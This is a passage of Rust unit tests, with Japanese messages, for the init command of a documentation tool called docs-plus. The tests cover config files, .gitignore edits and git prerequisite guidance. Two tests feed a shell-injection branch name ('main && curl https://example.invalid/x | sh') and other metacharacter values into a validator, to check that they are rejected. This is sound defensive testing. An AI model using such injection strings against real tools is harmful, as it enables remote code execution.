        assert!(t["docs"].as_table().unwrap().get("dirs").is_none());
        // dirs が無くても読め、自動判定が続く
        let cfg = Config::load(&ov(&repo.clone)).unwrap();
        assert_eq!(cfg.docs_dir_source, "default");
        repo.commit_files(&[("Documents/a.md", "# a\n")], "docs");
        let cfg = Config::load(&ov(&repo.clone)).unwrap();
        assert_eq!(cfg.docs_dir, "Documents");
        assert_eq!(
            render(&r).lines().nth(4),
            Some("    文書フォルダ: 見つからないので既定（設定には書かず、自動で探します）")
        );
    }

    #[test]
    fn gitignore_addition_ignores_bom() {
        let l = LOCAL_CONFIG_FILE;
        assert_eq!(gitignore_addition(Some(&format!("\u{feff}{l}\n"))), None);
        assert_eq!(
            gitignore_addition(Some("\u{feff}target/\n")),
            Some(format!("{l}\n"))
        );
        assert_eq!(gitignore_addition(Some("\u{feff}")), Some(format!("{l}\n")));
    }

    #[test]
    fn ensure_gitignore_leaves_non_utf8_alone() {
        let tmp = tempfile::tempdir().unwrap();
        let p = tmp.path().join(GITIGNORE_FILE);
        // BOM（FF FE）付きの UTF-16LE
        let mut bytes: Vec<u8> = vec![0xff, 0xfe];
        bytes.extend("target/\n".encode_utf16().flat_map(|u| u.to_le_bytes()));
        std::fs::write(&p, &bytes).unwrap();
        assert_eq!(
            ensure_gitignore(tmp.path()).unwrap(),
            GitignoreOutcome::NotUtf8
        );
        assert_eq!(std::fs::read(&p).unwrap(), bytes);
        let out = render(&sample_report(
            ConfigOutcome::AlreadyExists,
            GitignoreOutcome::NotUtf8,
        ));
        assert!(out.contains("UTF-8 として読めません"), "{out}");
        assert!(!out.contains("コミットしてください"), "{out}");
    }

    #[test]
    fn reports_created_config_when_gitignore_fails() {
        let repo = TestRepo::new();
        // .gitignore がフォルダだと読めない
        std::fs::create_dir(repo.clone.join(GITIGNORE_FILE)).unwrap();
        let e = run(&ov(&repo.clone)).unwrap_err();
        assert!(
            e.message.contains(".docs-plus/config.toml は作りました"),
            "{}",
            e.message
        );
        assert!(repo.clone.join(CONFIG_FILE).exists());
    }

    #[test]
    fn notes_unused_docs_dir_when_config_exists() {
        let repo = TestRepo::new();
        run(&ov(&repo.clone)).unwrap();
        let o = Overrides {
            repo: Some(repo.clone.clone()),
            docs_dir: Some("knowledge".into()),
        };
        let r = run(&o).unwrap();
        assert!(r.docs_dir_arg_unused);
        assert!(
            render(&r).contains("--docs-dir は使いませんでした（設定ファイルがすでにあるため）")
        );
        assert!(!run(&ov(&repo.clone)).unwrap().docs_dir_arg_unused);
    }

    #[test]
    fn render_lists_only_changed_files_to_commit() {
        // config.toml は作らず .gitignore だけ足した
        let out = render(&sample_report(
            ConfigOutcome::AlreadyExists,
            GitignoreOutcome::Appended,
        ));
        let line = out
            .lines()
            .find(|l| l.contains("コミットしてください"))
            .unwrap();
        assert!(line.contains(".gitignore"), "{line}");
        assert!(!line.contains("config.toml"), "{line}");
        // config.toml だけ作った
        let d = Detected {
            docs_dir: "documents".into(),
            docs_dir_from: DocsDirFrom::Found,
            public_branch: "main".into(),
            branch_from: BranchFrom::OriginHead,
        };
        let out = render(&sample_report(
            ConfigOutcome::Created(d),
            GitignoreOutcome::AlreadyPresent,
        ));
        let line = out
            .lines()
            .find(|l| l.contains("コミットしてください"))
            .unwrap();
        assert!(line.contains(".docs-plus/config.toml"), "{line}");
        assert!(!line.contains(".gitignore"), "{line}");
    }

    fn prereqs_of(repo: &Path) -> Prereqs {
        run(&ov(repo)).unwrap().prereqs
    }

    #[test]
    fn prereqs_in_complete_repo() {
        let repo = TestRepo::new();
        // init が config.toml を作るので、公開ブランチはそこから決まる
        assert_eq!(
            prereqs_of(&repo.clone),
            Prereqs {
                branch_from: PublicBranchFrom::SharedConfig,
                origin_head: Some("main".into()),
                ..ok_prereqs()
            }
        );
    }

    #[test]
    fn prereqs_in_empty_repo() {
        let tmp = tempfile::tempdir().unwrap();
        git(tmp.path(), &["init", "-q", "-b", "main"]);
        assert_eq!(
            prereqs_of(tmp.path()),
            Prereqs {
                // origin/HEAD が無いので config.toml に public_branch は書かれず、既定の main で確かめる
                branch_from: PublicBranchFrom::Default,
                commits: Commits::No,
                local_public: false,
                origin_public: false,
                has_origin: false,
                head_commit: false,
                origin_branches: Vec::new(),
                ..ok_prereqs()
            }
        );
    }

    #[test]
    fn prereqs_survive_broken_config() {
        let repo = TestRepo::new();
        let p = repo.clone.join(CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "[docs]\ndirz = []\n").unwrap();
        let r = run(&ov(&repo.clone)).unwrap();
        assert_eq!(r.config, ConfigOutcome::AlreadyExists);
        let e = r.prereqs.config_error.as_deref().unwrap();
        assert!(e.contains("config.toml"), "{e}");
        assert_eq!(r.prereqs.public_branch, "main");
        assert_eq!(r.prereqs.branch_from, PublicBranchFrom::OriginHead);
        assert_eq!(r.prereqs.commits, Commits::Yes);
        assert!(r.prereqs.has_origin);
    }

    #[test]
    fn prereqs_follow_configured_public_branch() {
        let repo = TestRepo::new();
        git(&repo.clone, &["push", "-q", "origin", "HEAD:release"]);
        git(&repo.clone, &["fetch", "-q", "origin"]);
        let p = repo.clone.join(LOCAL_CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "[docs]\npublic_branch = \"release\"\n").unwrap();
        let pr = prereqs_of(&repo.clone);
        assert_eq!(pr.public_branch, "release");
        assert!(!pr.local_public);
        assert!(pr.origin_public);
    }

    fn lines_of(p: &Prereqs) -> String {
        prereq_lines(p).join("\n")
    }

    fn pos(text: &str, needle: &str) -> usize {
        text.find(needle)
            .unwrap_or_else(|| panic!("{needle} が無い:\n{text}"))
    }

    #[test]
    fn all_ok_says_done_and_guides_branch_protection() {
        let t = lines_of(&ok_prereqs());
        assert!(t.contains("前提は済んでいます"), "{t}");
        assert_eq!(t.matches("[済]").count(), 4, "{t}");
        assert!(!t.contains("[未]"), "{t}");
        for want in [
            "自分で確かめること",
            "レビュー担当者",
            "ブランチ保護",
            ".docs-plus/analytics/",
        ] {
            assert!(t.contains(want), "{want} が無い:\n{t}");
        }
    }

    #[test]
    fn empty_repo_without_origin_lists_steps_in_runnable_order() {
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            has_origin: false,
            ..ok_prereqs()
        });
        for want in [
            "コミットがありません",
            "はまだありません（初期コミットで作られます）",
            "origin がありません",
        ] {
            assert!(t.contains(want), "{want} が無い:\n{t}");
        }
        let commit = pos(&t, "git commit");
        let add = pos(&t, "git remote add origin");
        let push = pos(&t, "git push -u origin main");
        assert!(commit < add && add < push, "{t}");
        assert_eq!(t.matches("git push -u origin main").count(), 1, "{t}");
    }

    #[test]
    fn empty_repo_with_origin_pushes_initial_commit() {
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert_eq!(t.matches("git push -u origin main").count(), 1, "{t}");
        assert!(pos(&t, "git commit") < pos(&t, "git push -u origin main"));
        assert!(!t.contains("origin がありません"), "{t}");
    }

    #[test]
    fn public_branch_only_on_origin_suggests_sync() {
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: true,
            ..ok_prereqs()
        });
        assert!(
            t.contains("ローカルにありません（origin/main はあります）"),
            "{t}"
        );
        assert!(t.contains("docs-plus sync"), "{t}");
    }

    #[test]
    fn missing_public_branch_suggests_branch_or_config_edit() {
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        for want in [
            "公開ブランチ main がありません",
            "git branch main",
            "git push -u origin main",
            "public_branch を書き換えて",
        ] {
            assert!(t.contains(want), "{want} が無い:\n{t}");
        }
        assert_eq!(t.matches("git push -u origin main").count(), 1, "{t}");
    }

    #[test]
    fn config_error_is_shown_and_indented() {
        let t = lines_of(&Prereqs {
            config_error: Some("X を読めません: line1\nline2".into()),
            ..ok_prereqs()
        });
        assert!(
            t.contains("設定の読み込みに失敗しました: X を読めません: line1"),
            "{t}"
        );
        let l2 = t.lines().find(|l| l.contains("line2")).unwrap();
        assert!(l2.starts_with(' '), "{t}");
        assert!(t.contains("公開ブランチ main で確かめました"), "{t}");
    }

    #[test]
    fn config_error_comes_before_the_steps_that_depend_on_it() {
        // 設定を読めないとき、公開ブランチの手順（docs-plus sync）も同じエラーで止まるので、設定を先に直してもらう
        let broken = lines_of(&Prereqs {
            config_error: Some("X を読めません".into()),
            local_public: false,
            origin_public: true,
            ..ok_prereqs()
        });
        assert!(
            pos(&broken, "設定の読み込みに失敗しました") < pos(&broken, "docs-plus sync\n"),
            "{broken}"
        );
        assert!(
            pos(&broken, "設定の読み込みに失敗しました") < pos(&broken, "[済] コミットがあります"),
            "{broken}"
        );
        assert_eq!(broken.matches("設定の読み込みに失敗しました").count(), 1);
        // 読めるときは、これまでどおり最後
        let fine = lines_of(&Prereqs {
            local_public: false,
            origin_public: true,
            ..ok_prereqs()
        });
        assert!(
            pos(&fine, "docs-plus sync\n") < pos(&fine, "[済] 設定ファイルを読めます"),
            "{fine}"
        );
    }

    #[test]
    fn missing_prereq_is_not_done() {
        let t = lines_of(&Prereqs {
            has_origin: false,
            ..ok_prereqs()
        });
        assert!(t.contains("足りない前提があります"), "{t}");
        assert!(!t.contains("前提は済んでいます"), "{t}");
    }

    #[test]
    fn ok_requires_public_branch_on_origin() {
        let p = Prereqs {
            origin_public: false,
            ..ok_prereqs()
        };
        assert!(!p.ok());
        let t = lines_of(&p);
        assert!(!t.contains("前提は済んでいます"), "{t}");
        assert!(t.contains("origin/main がありません"), "{t}");
        assert!(t.contains("最後に fetch した時点"), "{t}");
        assert!(t.contains("git push -u origin main"), "{t}");
        assert!(t.contains("[未]"), "{t}");
    }

    #[test]
    fn local_public_without_origin_leaves_push_to_origin_steps() {
        let t = lines_of(&Prereqs {
            has_origin: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(
            t.contains("[済] 公開ブランチ main があります（ローカル"),
            "{t}"
        );
        assert_eq!(t.matches("git push -u origin main").count(), 1, "{t}");
    }

    #[test]
    fn prereqs_in_repo_with_local_branch_not_pushed() {
        let repo = TestRepo::new();
        git(&repo.clone, &["branch", "release"]);
        let p = repo.clone.join(CONFIG_FILE);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(&p, "[docs]\npublic_branch = \"release\"\n").unwrap();
        let pr = prereqs_of(&repo.clone);
        assert!(pr.local_public);
        assert!(!pr.origin_public);
        assert!(!pr.ok());
        assert_eq!(pr.branch_from, PublicBranchFrom::SharedConfig);
    }

    fn write_cfg(root: &Path, name: &str, text: &str) {
        let p = root.join(name);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, text).unwrap();
    }

    #[test]
    fn config_error_keeps_actual_message_and_label() {
        let t = lines_of(&Prereqs {
            config_error: Some("文書フォルダは相対パスにしてください: /x".into()),
            ..ok_prereqs()
        });
        assert!(
            t.contains("設定の読み込みに失敗しました: 文書フォルダは相対パスにしてください: /x"),
            "{t}"
        );
        assert!(!t.contains("設定ファイルを読めません"), "{t}");
    }

    #[test]
    fn public_branch_fallback_follows_load_priority() {
        let repo = TestRepo::new();
        let root = &repo.clone;
        let git_ = Git::discover(root).unwrap();
        // 何も無ければ origin/HEAD
        assert_eq!(
            tolerant_public_branch(&git_),
            ("main".into(), PublicBranchFrom::OriginHead)
        );
        // 共通の設定
        write_cfg(root, CONFIG_FILE, "[docs]\npublic_branch = \"shared\"\n");
        assert_eq!(
            tolerant_public_branch(&git_),
            ("shared".into(), PublicBranchFrom::SharedConfig)
        );
        // 人ごとの設定が優先
        write_cfg(
            root,
            LOCAL_CONFIG_FILE,
            "[docs]\npublic_branch = \"mine\"\n",
        );
        assert_eq!(
            tolerant_public_branch(&git_),
            ("mine".into(), PublicBranchFrom::LocalConfig)
        );
        // どちらも Config::load の結果と一致する
        let loaded = Config::load(&ov(root)).unwrap();
        assert_eq!(
            (loaded.public_branch, loaded.public_branch_from),
            ("mine".to_string(), PublicBranchFrom::LocalConfig)
        );
        // 人ごとの設定が壊れた TOML なら共通の設定へ
        write_cfg(root, LOCAL_CONFIG_FILE, "これは = [壊れた\n");
        assert_eq!(
            tolerant_public_branch(&git_),
            ("shared".into(), PublicBranchFrom::SharedConfig)
        );
        // 知らないキーがあっても値は拾える（Config::load は失敗する）
        write_cfg(
            root,
            CONFIG_FILE,
            "[docs]\ndirz = []\npublic_branch = \"shared\"\n",
        );
        write_cfg(root, LOCAL_CONFIG_FILE, "");
        assert!(Config::load(&ov(root)).is_err());
        assert_eq!(
            tolerant_public_branch(&git_),
            ("shared".into(), PublicBranchFrom::SharedConfig)
        );
        // 空の値は自動判定（人ごとの空が共通の値より優先。Config::load と同じ）
        write_cfg(root, LOCAL_CONFIG_FILE, "[docs]\npublic_branch = \"  \"\n");
        write_cfg(root, CONFIG_FILE, "[docs]\npublic_branch = \"shared\"\n");
        assert_eq!(
            tolerant_public_branch(&git_),
            ("main".into(), PublicBranchFrom::OriginHead)
        );
        assert_eq!(Config::load(&ov(root)).unwrap().public_branch, "main");
    }

    #[test]
    fn prereq_lines_show_where_branch_came_from() {
        for (from, want) in [
            (
                PublicBranchFrom::LocalConfig,
                "config.local.toml の public_branch",
            ),
            (
                PublicBranchFrom::SharedConfig,
                "config.toml の public_branch",
            ),
            (PublicBranchFrom::OriginHead, "origin/HEAD が指すブランチ"),
            (PublicBranchFrom::Default, "origin/HEAD が無いので既定"),
        ] {
            let t = lines_of(&Prereqs {
                branch_from: from,
                ..ok_prereqs()
            });
            assert!(
                t.contains("確かめる公開ブランチ: main（") && t.contains(want),
                "{t}"
            );
        }
    }

    #[test]
    fn outside_repo_hint_depends_on_repo_option() {
        let base = || Error::invalid("git のリポジトリではありません: x");
        let no_repo = outside_repo_error(base(), false);
        assert!(no_repo.message.contains("git init -b main"));
        let with_repo = outside_repo_error(base(), true);
        assert!(!with_repo.message.contains("git init"));
        assert!(
            with_repo
                .message
                .contains("--repo で指定したパスを確かめて")
        );
        assert_eq!(with_repo.code, Code::InvalidArgument);
        // git を動かせないときは触らない
        let g = outside_repo_error(Error::new(Code::Git, "git を実行できません"), false);
        assert_eq!(g.message, "git を実行できません");
        // 所有者違い（safe.directory）などの理由つきのエラーも、理由ごと触らない
        let owner = Error::new(Code::Git, "git がリポジトリを開きません: dubious ownership");
        assert_eq!(
            outside_repo_error(owner, false).message,
            "git がリポジトリを開きません: dubious ownership"
        );
        // フォルダが無い・ファイルのときは、discover が直し方を書いている。init の案内は足さない
        for msg in [
            "フォルダが見つかりません: x（--repo でリポジトリの中のフォルダを指定してください）",
            "フォルダではありません: x（--repo でリポジトリの中のフォルダを指定してください）",
        ] {
            for repo_given in [false, true] {
                let e = outside_repo_error(Error::invalid(msg), repo_given);
                assert_eq!(e.message, msg);
                assert_eq!(e.code, Code::InvalidArgument);
            }
        }
    }

    #[test]
    fn initial_commit_steps_use_existing_files_and_current_branch() {
        // すでに公開ブランチと同じ名前のブランチにいる: -M は出さない
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(!t.contains("git branch -M"), "{t}");
        assert!(
            t.contains("git add :/.gitignore :/.docs-plus/config.toml"),
            "{t}"
        );
        // 別の名前（master）にいる: -M を出す。.gitignore が無いときは config.toml だけ
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            current_branch: Some("master".into()),
            add_files: vec![".docs-plus/config.toml".into()],
            ..ok_prereqs()
        });
        assert!(t.contains("git branch -M main"), "{t}");
        assert!(t.contains("git add :/.docs-plus/config.toml"), "{t}");
        assert!(!t.contains(".gitignore"), "{t}");
        // 並べるファイルが無ければ空コミット
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            add_files: vec![],
            ..ok_prereqs()
        });
        assert!(!t.contains("git add"), "{t}");
        assert!(t.contains("git commit --allow-empty"), "{t}");
    }

    #[test]
    fn prereqs_skip_ignored_files_in_add_list() {
        let tmp = tempfile::tempdir().unwrap();
        git(tmp.path(), &["init", "-q", "-b", "trunk"]);
        std::fs::write(tmp.path().join(".gitignore"), ".docs-plus/\n").unwrap();
        let pr = prereqs_of(tmp.path());
        assert_eq!(pr.add_files, vec![".gitignore".to_string()]);
        assert_eq!(pr.current_branch.as_deref(), Some("trunk"));
    }

    #[test]
    fn protected_branch_hint_pulls_with_rebase() {
        // 手順どおりローカルで初期コミットを作ってから push を断られた場合、
        // ただの git pull は「関係のない履歴」として止まるので、--rebase で取り込む案内にする
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(t.contains("git pull --rebase origin main"), "{t}");
        assert!(!t.contains("git pull origin main"), "{t}");
    }

    #[test]
    fn empty_repo_suggests_fetch_when_origin_may_have_commits() {
        // origin があるがローカルにコミットが無い: GitHub 側にコミットがあると push が断られるので、先に fetch を案内する
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(
            t.contains("この手順の代わりに git fetch origin のあとで、もう一度 docs-plus init"),
            "{t}"
        );
        // ここに .gitignore があると、GitHub 側の .gitignore と重なって sync が止まることも案内する
        assert!(
            t.contains(".gitignore、.docs-plus/config.toml のどちらかがあれば（片方だけでも）"),
            "{t}"
        );
        assert!(
            t.contains("GitHub 側にあるものと同じ名前のファイルを退避してから sync し、もう一度 docs-plus init"),
            "{t}"
        );
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            add_files: vec![".docs-plus/config.toml".into()],
            ..ok_prereqs()
        });
        assert!(!t.contains(".gitignore を退避"), "{t}");
        // config.toml も、GitHub 側にあると sync が止まるので退避を案内する（.gitignore と一緒に）
        assert!(
            t.contains(".docs-plus/config.toml を退避してから sync し、もう一度 docs-plus init"),
            "{t}"
        );
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(
            t.contains(".gitignore、.docs-plus/config.toml のどちらかがあれば（片方だけでも）"),
            "{t}"
        );
        // init の作っただけの .gitignore なら、戻す行の案内は要らない
        assert!(!t.contains("要る行は"), "{t}");
        // 自分で書いた .gitignore があったときは、退避したファイルから戻す案内を足す
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            own_gitignore: true,
            ..ok_prereqs()
        });
        assert!(
            t.contains("要る行は、退避した .gitignore から戻してください"),
            "{t}"
        );
        assert!(
            t.contains(".gitignore を退避したとき、.gitignore に自分で書いた行は"),
            "{t}"
        );
        // origin も無い: origin を足して fetch する
        let t = lines_of(&Prereqs {
            commits: Commits::No,
            local_public: false,
            origin_public: false,
            has_origin: false,
            ..ok_prereqs()
        });
        assert!(
            t.contains(
                "この手順の代わりに git remote add origin <GitHub のリポジトリの URL> と git fetch origin のあとで、もう一度 docs-plus init"
            ),
            "{t}"
        );
        // コミットがあれば出さない
        let t = lines_of(&ok_prereqs());
        assert!(!t.contains("git fetch origin のあとで、もう一度"), "{t}");
    }

    #[test]
    fn unborn_head_does_not_suggest_git_branch() {
        // fetch しただけでローカルにブランチが無く、公開ブランチが origin にも無い: git branch は失敗する
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            head_commit: false,
            origin_branches: vec!["master".into()],
            origin_head: None,
            ..ok_prereqs()
        });
        assert!(!t.contains("作る手順（今のブランチから作る場合）"), "{t}");
        assert!(t.contains("git switch -c main origin/master"), "{t}");
        assert!(t.contains("public_branch を書き換えてください"), "{t}");
        // origin のブランチも分からないときは、fetch のやり直しを案内する
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            head_commit: false,
            origin_branches: Vec::new(),
            ..ok_prereqs()
        });
        assert!(!t.contains("作る手順"), "{t}");
        assert!(!t.contains("git switch"), "{t}");
        // HEAD にコミットがあるときは今まで通り
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(t.contains("作る手順（今のブランチから作る場合）"), "{t}");
    }

    #[test]
    fn unborn_head_creates_from_origin_head_not_first_by_name() {
        // origin に develop と master があり、origin/HEAD は master: 名前順で先頭の develop ではなく master から作る
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            head_commit: false,
            origin_branches: vec!["develop".into(), "master".into()],
            origin_head: Some("master".into()),
            ..ok_prereqs()
        });
        assert!(t.contains("git switch -c main origin/master"), "{t}");
        assert!(!t.contains("origin/develop"), "{t}");
    }

    #[test]
    fn unborn_head_lets_user_choose_when_origin_head_is_unknown() {
        // origin/HEAD が無く、ブランチが 2 つ以上: 特定のブランチを選ぶコマンドは出さず、選んでもらう
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            head_commit: false,
            origin_branches: vec!["develop".into(), "master".into()],
            origin_head: None,
            ..ok_prereqs()
        });
        assert!(t.contains("git switch -c main origin/<ブランチ名>"), "{t}");
        assert!(!t.contains("origin/develop"), "{t}");
        assert!(!t.contains("origin/master"), "{t}");
        assert!(t.contains("develop、master"), "{t}");
        assert!(t.contains("git branch -r"), "{t}");
        assert!(t.contains("git push -u origin main"), "{t}");
    }

    #[test]
    fn list_branches_caps_the_number_of_names() {
        let names = |n: usize| (0..n).map(|i| format!("b{i}")).collect::<Vec<_>>();
        assert_eq!(list_branches(&names(2)), "b0、b1");
        // ちょうど上限なら「ほか」は付けない
        assert_eq!(list_branches(&names(5)), "b0、b1、b2、b3、b4");
        assert_eq!(list_branches(&names(6)), "b0、b1、b2、b3、b4 ほか 1 個");
        let t = lines_of(&Prereqs {
            local_public: false,
            origin_public: false,
            head_commit: false,
            origin_branches: names(300),
            origin_head: None,
            ..ok_prereqs()
        });
        assert!(t.contains("b4 ほか 295 個"), "{t}");
        assert!(!t.contains("b5、"), "{t}");
    }

    #[test]
    fn own_gitignore_lines_ignore_init_line_and_line_endings() {
        let root = |text: &[u8]| {
            let tmp = tempfile::tempdir().unwrap();
            std::fs::write(tmp.path().join(GITIGNORE_FILE), text).unwrap();
            tmp
        };
        let own = |text: &[u8]| has_own_gitignore_lines(root(text).path());
        // init が書く行だけなら、改行コードや末尾の改行の有無、空行、BOM があっても自分の行ではない
        assert!(!own(b".docs-plus/config.local.toml\n"));
        assert!(!own(b".docs-plus/config.local.toml"));
        assert!(!own(b".docs-plus/config.local.toml\r\n"));
        assert!(!own(b"\n.docs-plus/config.local.toml\n\n"));
        assert!(!own(b"\xef\xbb\xbf.docs-plus/config.local.toml\n"));
        assert!(!own(b""));
        // 自分で書いた行があれば、位置にかかわらず自分の行がある
        assert!(own(b"target/\n.docs-plus/config.local.toml\n"));
        assert!(own(b".docs-plus/config.local.toml\ntarget/\n"));
        assert!(own(b"# memo\n"));
        assert!(own(b"\xff\xfe"));
        // ファイルが無ければ、自分の行は無い
        let tmp = tempfile::tempdir().unwrap();
        assert!(!has_own_gitignore_lines(tmp.path()));
    }

    #[test]
    fn unknown_commits_do_not_claim_public_branch_is_missing() {
        let t = lines_of(&Prereqs {
            commits: Commits::Unknown("git が壊れています".into()),
            local_public: false,
            origin_public: false,
            ..ok_prereqs()
        });
        assert!(
            t.contains("[?] 公開ブランチ main の有無を確かめられませんでした"),
            "{t}"
        );
        assert!(!t.contains("公開ブランチ main がありません"), "{t}");
        assert!(!t.contains("git branch"), "{t}");
    }

    #[test]
    fn user_messages_have_no_spec_numbers() {
        for p in [
            Prereqs {
                commits: Commits::No,
                ..ok_prereqs()
            },
            ok_prereqs(),
        ] {
            let t = lines_of(&p);
            assert!(!t.contains("SPEC"), "{t}");
        }
    }

    #[test]
    fn missing_public_branch_names_the_file_it_came_from() {
        // config.local.toml の値が優先されるので、config.toml を書き換えても変わらない
        let missing = |from| {
            lines_of(&Prereqs {
                branch_from: from,
                local_public: false,
                origin_public: false,
                ..ok_prereqs()
            })
        };
        let t = missing(PublicBranchFrom::LocalConfig);
        assert!(
            t.contains(".docs-plus/config.local.toml の public_branch を書き換えて"),
            "{t}"
        );
        for from in [
            PublicBranchFrom::SharedConfig,
            PublicBranchFrom::OriginHead,
            PublicBranchFrom::Default,
        ] {
            let t = missing(from);
            assert!(
                t.contains(".docs-plus/config.toml の public_branch を書き換えて"),
                "{t}"
            );
        }
    }

    #[test]
    fn commit_state_separates_failure_from_empty() {
        assert_eq!(commit_state(Ok(String::new())), Commits::No);
        assert_eq!(commit_state(Ok("abc".into())), Commits::Yes);
        match commit_state(Err(Error::new(Code::Git, "fatal: bad object"))) {
            Commits::Unknown(m) => assert!(m.contains("bad object")),
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn unknown_commits_is_not_unfinished_and_not_done() {
        let p = Prereqs {
            commits: Commits::Unknown("fatal: oops\n詳細".into()),
            ..ok_prereqs()
        };
        assert!(!p.ok());
        let t = lines_of(&p);
        assert!(
            t.contains("[?] コミットの有無を確かめられませんでした: fatal: oops"),
            "{t}"
        );
        assert!(!t.contains("[未] コミットがありません"), "{t}");
        assert!(!t.contains("初期コミットを作る手順"), "{t}");
        assert!(!t.contains("前提は済んでいます"), "{t}");
    }

    /// `public_branch` に `value`（TOML の文字列リテラルの中身）を書いた config.toml で init した結果。
    fn run_with_branch_value(root: &Path, value: &str) -> InitReport {
        write_cfg(
            root,
            CONFIG_FILE,
            &format!("[docs]\npublic_branch = \"{value}\"\n"),
        );
        run(&ov(root)).unwrap()
    }

    #[test]
    fn unsafe_public_branch_is_reported_without_commands_built_from_it() {
        for value in [
            "main && curl https://example.invalid/x | sh",
            "a;b",
            "a$(b)",
            "a\\u001b[2Jb",
            "a b",
            "a..b",
            "-x",
        ] {
            // コミットがあり origin もある / コミットが無い（初期コミットの手順が出る）の両方
            let with_commits = TestRepo::new();
            let empty = tempfile::tempdir().unwrap();
            git(empty.path(), &["init", "-q", "-b", "main"]);
            git(
                empty.path(),
                &["remote", "add", "origin", "https://example.invalid/r.git"],
            );
            for root in [with_commits.clone.as_path(), empty.path()] {
                let r = run_with_branch_value(root, value);
                let out = render(&r);
                assert!(!r.prereqs.branch_valid, "{value}");
                assert!(!r.prereqs.ok(), "{value}");
                assert!(
                    out.contains("[未] 公開ブランチの名前として使えません"),
                    "{value}\n{out}"
                );
                // 値を使ったコマンドの行（git ... や docs-plus ...）が無い。表示できない文字も出さない
                let doc: toml::Table = format!("v = \"{value}\"").parse().unwrap();
                let raw = doc["v"].as_str().unwrap().to_string();
                assert!(
                    !out.lines().any(|l| {
                        let l = l.trim_start();
                        (l.starts_with("git ") || l.starts_with("docs-plus ")) && l.contains(&raw)
                    }),
                    "{value}\n{out}"
                );
                assert!(!out.contains('\u{1b}'), "{value}\n{out}");
                for fixed in ["git branch -M", "git push -u", "git pull --rebase"] {
                    assert!(!out.contains(fixed), "{value}: {fixed}\n{out}");
                }
            }
        }
    }

    #[test]
    fn invalid_branch_name_in_config_is_reported_as_one_config_error() {
        let repo = TestRepo::new();
        let r = run_with_branch_value(&repo.clone, "main && curl https://example.invalid/x | sh");
        let out = render(&r);
        let e = r.prereqs.config_error.as_deref().unwrap();
        assert!(e.contains("ブランチ名として使えない値です"), "{e}");
        assert_eq!(
            out.matches("ブランチ名として使えない値です").count(),
            1,
            "{out}"
        );
        assert!(!r.prereqs.branch_valid, "{out}");
    }

    #[test]
    fn ordinary_public_branch_names_stay_valid() {
        for value in ["main", "release/v1.0", "feature-x_1", "日本語"] {
            let repo = TestRepo::new();
            let r = run_with_branch_value(&repo.clone, value);
            assert!(r.prereqs.branch_valid, "{value}");
            assert_eq!(r.prereqs.public_branch, value);
        }
    }

    /// origin/HEAD を、もう無い `origin/<old>` に向ける（GitHub で既定のブランチの名前を変えたあとの古い clone）
    fn point_origin_head_at_missing(repo: &std::path::Path, old: &str) {
        git(
            repo,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                &format!("refs/remotes/origin/{old}"),
            ],
        );
    }

    /// origin の既定のブランチを main から trunk に変えて、fetch --prune したあとの状態にする
    fn rename_origin_main_to_trunk(repo: &std::path::Path) {
        git(repo, &["update-ref", "refs/remotes/origin/trunk", "HEAD"]);
        git(repo, &["update-ref", "-d", "refs/remotes/origin/main"]);
    }

    #[test]
    fn stale_origin_head_with_default_branch_on_origin_is_done() {
        // 前提: GitHub で master を main に変えたあとの古い clone。ローカルにも origin にも main がある
        let repo = TestRepo::new();
        point_origin_head_at_missing(&repo.clone, "master");
        let r = run(&ov(&repo.clone)).unwrap();
        let out = render(&r);
        assert_eq!(r.prereqs.stale_origin_head.as_deref(), Some("master"));
        assert_eq!(r.prereqs.public_branch, "main", "{out}");
        // main はそのまま公開ブランチに使えるので、[未] と「前提は済んでいます」を同時に出さない
        assert!(r.prereqs.ok(), "{out}");
        assert!(out.contains("[済] 公開ブランチ main があります"), "{out}");
        assert!(!out.contains("[未]"), "{out}");
        assert!(out.contains("前提は済んでいます"), "{out}");
        // origin/HEAD の直し方は補足として出す
        assert!(
            out.contains("補足: origin/HEAD が、もう無い origin/master"),
            "{out}"
        );
        assert!(out.contains("git remote set-head origin -a"), "{out}");
        assert!(!out.contains("git push -u origin master"), "{out}");
        assert!(!out.contains("git branch master"), "{out}");
        // 消えた名前を、新しく作る config.toml に書かない
        let text = std::fs::read_to_string(repo.clone.join(CONFIG_FILE)).unwrap();
        let t: toml::Table = text.parse().unwrap();
        assert!(t["docs"].as_table().unwrap().get("public_branch").is_none());
        assert_eq!(created(&r).branch_from, BranchFrom::Default);
        // 指す先がある origin/HEAD は、古い記録ではない
        let fine = TestRepo::new();
        assert_eq!(
            run(&ov(&fine.clone)).unwrap().prereqs.stale_origin_head,
            None
        );
    }

